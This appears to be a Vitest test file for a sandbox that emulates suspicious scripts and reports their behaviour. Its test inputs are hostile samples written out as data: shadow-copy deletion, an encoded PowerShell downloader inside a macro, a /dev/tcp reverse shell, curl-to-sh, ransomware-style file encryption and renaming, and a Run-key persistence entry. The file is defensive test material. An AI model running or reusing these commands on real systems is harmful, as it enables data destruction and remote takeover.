import { describe, expect, it } from 'vitest';
import { detonate, fromBase64 } from '../src/index';

/** btoa is in browsers and Node alike, but not in the types of this package. */
const { btoa } = globalThis as unknown as { btoa(s: string): string };
const wide = (s: string) => btoa([...s].map((c) => `${c}\0`).join(''));
const does = (name: string, body: string) => detonate(name, body).findings.map((f) => f.does).join('; ');

describe('the computer in the sandbox', () => {
  it('runs a command put together from pieces, which no text search finds', () => {
    expect(does('a.bat', '@echo off\nset a=vssa\nset b=dmin\n%a%%b% delete shadows /all /quiet')).toMatch(/Deletes the backups/);
    expect(does('a.ps1', "$x = 'vss' + 'admin delete shadows'\niex $x")).toMatch(/Runs a hidden script.*Deletes the backups|Deletes the backups/);
    expect(does('a.bat', 'v^ss^admin delete shadows /all')).toMatch(/Deletes the backups/);
  });

  it('does not take words for deeds', () => {
    expect(does('a.bat', 'echo vssadmin delete shadows\nrem mimikatz\n:: nc -e cmd 1.2.3.4 4444')).toBe('');
    expect(does('huong-dan.txt', 'vssadmin delete shadows /all')).toBe('');
    expect(does('setup.exe', "Phan mem ke toan. Don't close this window.\nCopyright 2026")).toBe('');
    expect(does('a.bat', 'if exist C:\\khong-co.txt vssadmin delete shadows\nexit\nvssadmin delete shadows')).toBe('');
  });

  it('opens base64 and follows a script that starts another', () => {
    expect(fromBase64(wide('dir'))).toBe('dir');
    const r = detonate('hoadon.docm', `Sub AutoOpen()\nShell "powershell -w hidden -enc ${wide("iwr http://203.0.113.9/p.exe -OutFile $env:TEMP\\p.exe; Start-Process $env:TEMP\\p.exe")}"\nEnd Sub`);
    expect(r.findings.map((f) => f.does)).toEqual(['Runs a macro when opened', 'Runs a hidden script', 'Fetches another program', 'Runs the program it fetched']);
    expect(r.contacts).toEqual(['203.0.113.9']);
    expect(r.processes.length).toBeGreaterThanOrEqual(3);
    expect(does('x.sh', `echo ${btoa('bash -i >& /dev/tcp/203.0.113.9/4444 0>&1')} | base64 -d | bash`)).toMatch(/Opens a remote shell/);
    expect(does('x.sh', 'curl -s http://203.0.113.9/i.sh | sh')).toMatch(/Fetches another program.*Runs the program it fetched/);
  });

  it('sees documents changed one after another', () => {
    const r = detonate('a.bat', 'for %%f in (C:\\Users\\lan\\Documents\\*) do ren "%%f" *.khoa');
    expect(r.findings.map((f) => f.does).join()).toMatch(/as ransomware does/);
    expect(r.steps.filter((s) => s.text.startsWith('Renamed'))).toHaveLength(4);
    expect(does('a.sh', 'for f in ~/Documents/*; do openssl enc -aes-256-cbc -in "$f" -out "$f.enc"; rm "$f"; done')).toMatch(/ransomware.*Deletes documents|Deletes documents.*ransomware/);
    expect(does('a.ps1', 'Get-ChildItem C:\\Users\\lan\\Documents | ForEach-Object { Rename-Item $_.FullName "$_.x" }')).toMatch(/ransomware/);
  });

  it('outwaits a file that sleeps, and stops one that never ends', () => {
    const r = detonate('a.bat', 'timeout /t 600\nreg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v upd /d C:\\x.exe /f');
    expect(r.findings.map((f) => f.does)).toEqual(['Waits a long time first, to outlast a sandbox', 'Starts with the computer']);
    expect(r.steps.at(-1)!.at).toBeGreaterThan(600_000);
    expect(detonate('a.bat', 'echo a.bat > b.bat\necho b.bat >> b.bat\nb.bat').cut).toBe(true);
  });
});
